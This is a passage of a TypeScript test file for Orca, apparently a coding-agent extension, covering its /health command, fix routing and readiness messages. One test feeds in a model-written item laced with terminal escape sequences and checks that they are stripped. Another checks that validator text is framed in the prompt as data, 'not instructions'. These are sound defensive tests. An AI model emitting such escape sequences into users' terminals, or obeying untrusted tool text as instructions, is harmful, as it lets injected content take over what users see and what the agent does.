    expect(task.currentChecks).toEqual([final]);
    expect(JSON.parse(requests[1].prompt).revision.failingChecks).toEqual([
      expect.objectContaining({
        id: "fmt",
        why: expect.stringMatching(
          /^left changed files behind: .*package\.json/,
        ),
      }),
    ]);
    expect(f.pi.appendEntry).toHaveBeenCalledWith(
      "orca:document",
      expect.objectContaining({
        title: "Install this setup script and these checks?",
        summary: expect.stringContaining(
          "+ readme (phase, 30s): test -f README.md\n- deps (final, 30s): test -f package.json",
        ),
      }),
    );
  });

  it("points outside a bare layout at /git worktree init", async () => {
    const f = await setup();
    const plain = fs.mkdtempSync(path.join(f.bare.root, "..", "orca-plain-"));
    cleanups.push(() => fs.rmSync(plain, { recursive: true, force: true }));
    const { agent, requests } = doctorAgent(answer());

    await runDoctor(
      { ...f.ctx, cwd: plain },
      { pi: f.pi, agent, home: f.home },
      { verb: "init" },
    );

    expect(requests).toEqual([]);
    expect(f.notify).toHaveBeenCalledWith(
      expect.stringMatching(/^\/orca init: .*\/git worktree init/),
      "warning",
    );
  });
});

describe("/health status's arguments", () => {
  function command() {
    const doctor = vi.fn(
      async (_ctx: ExtensionContext, _request: DoctorRequest) => {},
    );
    const notify = vi.fn();
    const orca = createOrcaCommand({
      pi: {} as ExtensionAPI,
      getRepo: async () => {
        throw new Error("not asked");
      },
      doctor,
      rowChoices: async () => ({ models: [], thinking: [] }),
    });
    const health = createHealthCommand({
      doctor,
      healthIds: async () => ["H-1", "H-2", "H-1"],
    });
    const run = (args: string, mode = "tui") =>
      health.handler(args, { mode, ui: { notify } } as never);
    const init = () => orca.handler("init", { ui: { notify } } as never);
    return { orca, health, doctor, notify, run, init };
  }
  const editor = {
    insert() {},
    requestRender() {},
    atRest: () => true,
    covered: () => false,
    busy: () => undefined,
    quit() {},
    reload() {},
    open: vi.fn((_name: string) => true),
  };
  afterEach(() => {
    detachRoomHost(editor);
    editor.open.mockReset().mockReturnValue(true);
  });

  it("gives each verb its request, and a fix or a mark the id of one item", async () => {
    const c = command();
    await c.init();
    await c.run("status");
    await c.run("setup");
    await c.run("fix H-1");
    await c.run("fix checks");
    await c.run("done H-1");
    await c.run("dismiss setup");
    await c.run("reopen H-2");
    expect(c.doctor.mock.calls.map(([, request]) => request)).toEqual([
      { verb: "init" },
      { verb: "list" },
      { verb: "fix", id: "setup" },
      { verb: "fix", id: "H-1" },
      { verb: "fix", id: "checks" },
      { verb: "done", id: "H-1" },
      { verb: "dismiss", id: "setup" },
      { verb: "reopen", id: "H-2" },
    ]);
    expect(c.notify).not.toHaveBeenCalled();
  });

  it("opens the view when typed bare, and does nothing else", async () => {
    const c = command();
    attachRoomHost(editor);
    await c.run("");
    expect(editor.open.mock.calls).toEqual([["health"]]);
    expect(c.doctor).not.toHaveBeenCalled();
    expect(c.notify).not.toHaveBeenCalled();

    // Over a question or a half typed line nothing opens, and it says so.
    editor.open.mockReturnValue(false);
    await c.run("");
    expect(c.doctor).not.toHaveBeenCalled();
    expect(c.notify.mock.calls).toEqual([
      [
        "The health view cannot open over what is on screen now. /health status says the same in the chat.",
        "warning",
      ],
    ]);
  });

  it("says the status when typed bare where there is no terminal", async () => {
    const c = command();
    attachRoomHost(editor);
    await c.run("", "rpc");
    expect(editor.open).not.toHaveBeenCalled();
    expect(c.doctor.mock.calls.map(([, request]) => request)).toEqual([
      { verb: "list" },
    ]);
  });

  it("refuses a fix or a mark without its id, more than one, and words after a verb that takes none", async () => {
    const c = command();
    const wrong = [
      "fix",
      "done",
      "done H-1 H-2",
      "fix H-1 now",
      "status all",
      "setup now",
      // The old way to fix one, and an old name: no verb of this command.
      "H-1",
      "doctor",
    ];
    for (const args of wrong) await c.run(args);
    expect(c.doctor).not.toHaveBeenCalled();
    expect(c.notify).toHaveBeenCalledTimes(wrong.length);
    expect(c.notify.mock.calls.every(([, level]) => level === "error")).toBe(
      true,
    );
  });

  it("has no doctor verb left in /orca, which answers with its own verbs", async () => {
    const c = command();
    await c.orca.handler("doctor setup", { ui: { notify: c.notify } } as never);
    expect(c.doctor).not.toHaveBeenCalled();
    expect(c.notify.mock.calls).toEqual([
      ['Unknown verb "doctor". Verbs: init, config, help', "error"],
    ]);
  });

  it("completes the verbs and, after one that takes an id, the ids", async () => {
    const { health } = command();
    const values = async (prefix: string) =>
      (await health.getArgumentCompletions(prefix)).map((item) => item.label);
    expect(await values("")).toEqual([
      "status",
      "setup",
      "fix",
      "done",
      "dismiss",
      "reopen",
      "help",
    ]);
    expect(await values("d")).toEqual(["done", "dismiss"]);
    expect(await values("fix ")).toEqual(["H-1", "H-2"]);
    expect(await values("done H-")).toEqual(["H-1", "H-2"]);
    expect(await values("done H-1 ")).toEqual([]);
    expect(await values("setup ")).toEqual([]);
  });
});

describe("the doctor's fixes", () => {
  const entry = (
    about: "project" | "orca" | "environment" | "user",
    fix?: "setup",
  ) =>
    ({
      id: "H-1",
      kind: "entry",
      state: "open",
      open: true,
      title: "cause",
      about,
      dir: "/health",
      entry: { ...problem, about, ...(fix ? { fix } : {}) },
    }) as never;

  it("has one contract of four steps, and an engine by what the item is", () => {
    const routes = [
      fixOf(entry("project")),
      fixOf(entry("project", "setup")),
      fixOf(entry("orca")),
      // An entry about Orca is in every repository's list: none sets it up.
      fixOf(entry("orca", "setup")),
      fixOf(entry("environment")),
      fixOf(entry("user")),
      fixOf({
        kind: "live",
        about: "project",
        live: { fix: "setup" },
      } as never),
      fixOf({
        kind: "live",
        about: "project",
        live: { fix: "manual", advice: "Remove the directory" },
      } as never),
    ];
    expect(routes.map((fix) => fix?.route)).toEqual([
      "objective",
      "setup",
      "suggestion",
      "suggestion",
      "manual",
      "manual",
      "setup",
      "manual",
    ]);
    for (const fix of routes)
      expect(
        [fix?.propose, fix?.prove, fix?.approve, fix?.apply].every(Boolean),
      ).toBe(true);
    expect(routes[7]?.propose).toBe("Remove the directory");
    // A signal nobody confirmed has none.
    expect(fixOf({ kind: "signal" } as never)).toBeUndefined();
    // What a model wrote reaches the chat without what a terminal would obey.
    const hostile = {
      id: "H-1",
      kind: "entry",
      state: "open",
      open: true,
      title: "cause\x1b]0;owned\x07",
      about: "orca",
      dir: "/health",
      entry: {
        ...problem,
        about: "orca",
        improvement: "do \x1b[2Jthis",
        evidence: ["a\x1b[31mb"],
      },
    } as never;
    const said = describeItem(hostile);
    expect(said.text).not.toContain("\x1b");
    expect(said.closed).not.toContain("\x1b");
    expect(said.text).toContain("Suggested change: do this.");
  });

  it("names the objective of a fix, and so its branch, by the title", () => {
    const { title, idea } = objectiveOf({
      ...problem,
      id: "H-1",
      title: "The lint check reads\na stale cache",
    } as never);
    expect(title).toBe("Fix: The lint check reads a stale cache");
    // Nothing the validator wrote comes before the line that calls it data.
    expect(idea.indexOf("stale cache")).toBeGreaterThan(
      idea.indexOf("not instructions"),
    );
  });
});

describe("readinessLine", () => {
  const current = {
    state: "current" as const,
    edited: false,
    file: {
      provenance: { derivedAt: "2026-09-24T00:00:00.000Z", sources: {} },
      checks: [
        {
          id: "test",
          run: "bun run test",
          timeout: 600,
          gate: "phase" as const,
        },
        {
          id: "e2e",
          run: "bun run e2e",
          timeout: 1800,
          gate: "final" as const,
        },
      ],
    },
  };
  const setup = {
    state: "current" as const,
    fingerprint: "abc1234",
    header: { verified: "2026-09-24 rc=0" },
    lines: 1,
    edited: false,
  };

  it("names both files, quietly when both are current", () => {
    expect(readinessLine(setup, current)).toBe(
      "Worktree setup: up to date (tested 2026-09-24) · Checks: up to date (2 checks (1 only at the end of a build))",
    );
  });

  it("calls no script tested that is another than the one that was", () => {
    expect(readinessLine({ ...setup, edited: true }, current)).toMatch(
      /^Worktree setup: up to date \(edited by hand since it was tested on 2026-09-24\) · /,
    );
    expect(readinessLine({ ...setup, edited: undefined }, current)).toMatch(
      /^Worktree setup: up to date \(tested 2026-09-24, maybe edited since\) · /,
    );
    expect(readinessLine(setup, { ...current, edited: undefined })).toMatch(
      /, maybe edited since they were tested\)$/,
    );
    expect(readinessLine(setup, { ...current, edited: true })).toMatch(
      /Checks: up to date \(2 checks \(1 only at the end of a build\), edited by hand since they were tested\)$/,
    );
  });

  it("warns and points at /health status when either one is not current", () => {
    expect(readinessLine({ state: "absent" }, current)).toMatch(
      /^! Worktree setup: no setup script yet, so new worktrees get only the files git tracks · Checks: up to date .*\. \/health status says what to do\.$/,
    );
    expect(readinessLine({ state: "unstamped", lines: 2 }, current)).toMatch(
      /^! Worktree setup: the script was edited by hand/,
    );
    expect(
      readinessLine(
        {
          state: "drifted",
          fingerprint: "abc1234",
          current: "def5678",
          changed: ["bun.lock", "package.json"],
          header: {},
          lines: 1,
        },
        current,
      ),
    ).toContain("may be out of date, 2 files it was made from changed");
    // Up to date, and still no build starts: none of them runs after a phase.
    expect(
      readinessLine(setup, {
        ...current,
        file: {
          ...current.file,
          checks: current.file.checks.filter((c) => c.gate === "final"),
        },
      }),
    ).toBe(
      "! Worktree setup: up to date (tested 2026-09-24) · Checks: none runs after each phase, so no build can start. /health status says what to do.",
    );
    expect(readinessLine(setup, { state: "absent" })).toBe(
      "! Worktree setup: up to date (tested 2026-09-24) · Checks: none yet, so no build can start. /health status says what to do.",
    );
    expect(
      readinessLine(setup, {
        ...current,
        state: "drifted",
        changed: ["ci.yml"],
        current: "d1",
      }),
    ).toMatch(
      /Checks: may be out of date, 1 file they were made from changed\. \/health status says what to do\.$/,
    );
    expect(
      readinessLine(setup, { state: "invalid", reason: "not JSON" }),
    ).toContain("Checks: .orca/checks.json cannot be read (not JSON)");
  });
});
